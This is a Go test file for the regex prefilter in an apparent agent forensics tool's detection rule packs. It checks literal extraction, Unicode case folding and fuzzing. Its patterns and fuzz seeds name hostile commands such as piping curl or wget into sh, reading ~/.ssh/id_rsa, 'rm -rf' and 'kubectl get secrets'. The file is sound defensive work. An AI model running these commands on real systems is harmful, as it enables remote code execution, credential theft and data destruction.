package rulepack

import (
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"sort"
	"testing"

	"github.com/efij/AgentDFIR/v5/internal/overlay"
	"github.com/efij/AgentDFIR/v5/internal/schema"
)

func TestRequiredLiterals(t *testing.T) {
	for _, tc := range []struct {
		re   string
		want []string // nil: no prefilter may be derived
	}{
		{`curl\s+http`, []string{"CURL"}},
		{`(?i)base64\s+-d`, []string{"BASE64"}},
		{`(curl|wget)\s+\S+\s*\|\s*(ba)?sh`, []string{"CURL", "WGET"}},
		{`\.ssh/id_[a-z]+`, []string{".SSH/ID_"}},
		{`(?:foo)?bar`, []string{"BAR"}},
		{`(?:foo)?(?:bar)?`, nil},              // nothing is mandatory
		{`[a-z]+@[a-z]+`, []string{"@"}[:0:0]}, // one-rune literal: not worth it
		{`a|[0-9]+`, nil},                      // an alternative with no literal
		{`x*`, nil},
		{`(?:ab){2,}`, []string{"AB"}},
	} {
		got := requiredLiterals(tc.re)
		if len(tc.want) == 0 {
			if got != nil {
				t.Errorf("%q: got prefilter %q, want none", tc.re, got)
			}
			continue
		}
		sort.Strings(got)
		sort.Strings(tc.want)
		if !reflect.DeepEqual(got, tc.want) {
			t.Errorf("%q: got %q, want %q", tc.re, got, tc.want)
		}
	}
}

// Case-insensitive matching in Go folds whole Unicode orbits: the long s
// matches "s" and the Kelvin sign matches "k". A prefilter that only
// lowercased would skip these and miss a match an attacker can craft.
func TestPrefilterFoldsLikeRegexp(t *testing.T) {
	for _, tc := range []struct{ re, subject string }{
		{`(?i)secret`, "ſecret"},
		{`(?i)kubectl`, "Kubectl"},
		{`(?i)SSH`, "ſſh"},
		{`(?i)ÅNGSTRÖM`, "Ångström"}, // Angstrom sign
	} {
		re := regexp.MustCompile(tc.re)
		if !re.MatchString(tc.subject) {
			t.Fatalf("setup: %q does not match %q", tc.re, tc.subject)
		}
		need := requiredLiterals(tc.re)
		if need == nil {
			t.Fatalf("%q: no prefilter derived", tc.re)
		}
		if !mayMatch(need, fold(tc.subject)) {
			t.Errorf("%q matches %q but the prefilter would skip it", tc.re, tc.subject)
		}
	}
}

// The prefilter may only ever let more through than the regex matches.
func FuzzPrefilterNeverSkipsAMatch(f *testing.F) {
	packs, _, err := Embedded()
	if err != nil {
		f.Fatal(err)
	}
	var rules []*Rule
	for _, p := range packs {
		for i := range p.Rules {
			if p.Rules[i].re != nil && p.Rules[i].need != nil {
				rules = append(rules, &p.Rules[i])
			}
		}
	}
	for _, seed := range []string{"curl http://x | sh", "cat ~/.ssh/id_rsa", "ſudo rm -rf", "base64 -d <<< x", "Kubectl get secrets"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, s string) {
		folded := fold(s)
		for _, r := range rules {
			if r.re.MatchString(s) && !mayMatch(r.need, folded) {
				t.Fatalf("rule %s matches %q but its prefilter %q skips it", r.ID, s, r.need)
			}
		}
	})
}

// Every shipped regex that gets a prefilter keeps matching what it
// matched: the embedded packs' rules are run with and without it over
// every event of a real case, when one is supplied.
//
//	AGENTDFIR_PREFILTER_CASE=/path/to/case.adfir go test -run RealCase ./internal/rulepack/
func TestPrefilterMatchesRealCase(t *testing.T) {
	pkg := os.Getenv("AGENTDFIR_PREFILTER_CASE")
	if pkg == "" {
		t.Skip("AGENTDFIR_PREFILTER_CASE not set")
	}
	events := overlay.ReadJSONL[schema.Event](filepath.Join(pkg, "normalized", "events.jsonl"))
	packs, _, err := Embedded()
	if err != nil {
		t.Fatal(err)
	}
	packs, _ = Dedupe(packs)
	with, err := Apply(packs, &schema.Normalized{Events: events}, pkg)
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range packs {
		for i := range p.Rules {
			p.Rules[i].need = nil
		}
	}
	without, err := Apply(packs, &schema.Normalized{Events: events}, pkg)
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(with, without) {
		t.Fatalf("prefilter changed the findings: %d with, %d without", len(with), len(without))
	}
	t.Logf("%d events, %d findings, identical with and without the prefilter", len(events), len(with))
}

// The literal prefilter is built only from match.regex, never for a fields
// rule, so a fields rule with a new modifier reaches eval whatever the
// casing of the record.
func TestPrefilterKeepsNewModifiers(t *testing.T) {
	packs, _, err := Embedded()
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range packs {
		for _, r := range p.Rules {
			if r.Match.Type == "fields" && r.need != nil {
				t.Errorf("fields rule %s has a literal prefilter", r.ID)
			}
		}
	}
	cases := []struct {
		c  FieldCond
		kv []string
	}{
		{fc("CommandLine", []string{"re", "i"}, "pentest"), []string{"CommandLine", "PenTest"}},
		{fc("A", []string{"fieldref"}, "B"), []string{"A", "Xy", "B", "xY"}},
		{fc("Ip", []string{"cidr"}, "10.0.0.0/8"), []string{"Ip", "10.9.9.9"}},
		{fc("Ip", []string{"cidr", "expand"}, "%home_net%"), []string{"Ip", "192.168.0.1"}},
		{fc("CommandLine", []string{"contains", "cased"}, "AbC"), []string{"CommandLine", "xAbCx"}},
	}
	for _, tc := range cases {
		r := procRule(t, map[string][][]FieldCond{"selection": sel(tc.c)}, "selection")
		if r.need != nil {
			t.Errorf("%v: prefilter set", tc.c)
		}
		if ok, _ := r.MatchRecord(proc(tc.kv...)); !ok {
			t.Errorf("%v missed %v", tc.c, tc.kv)
		}
	}
}
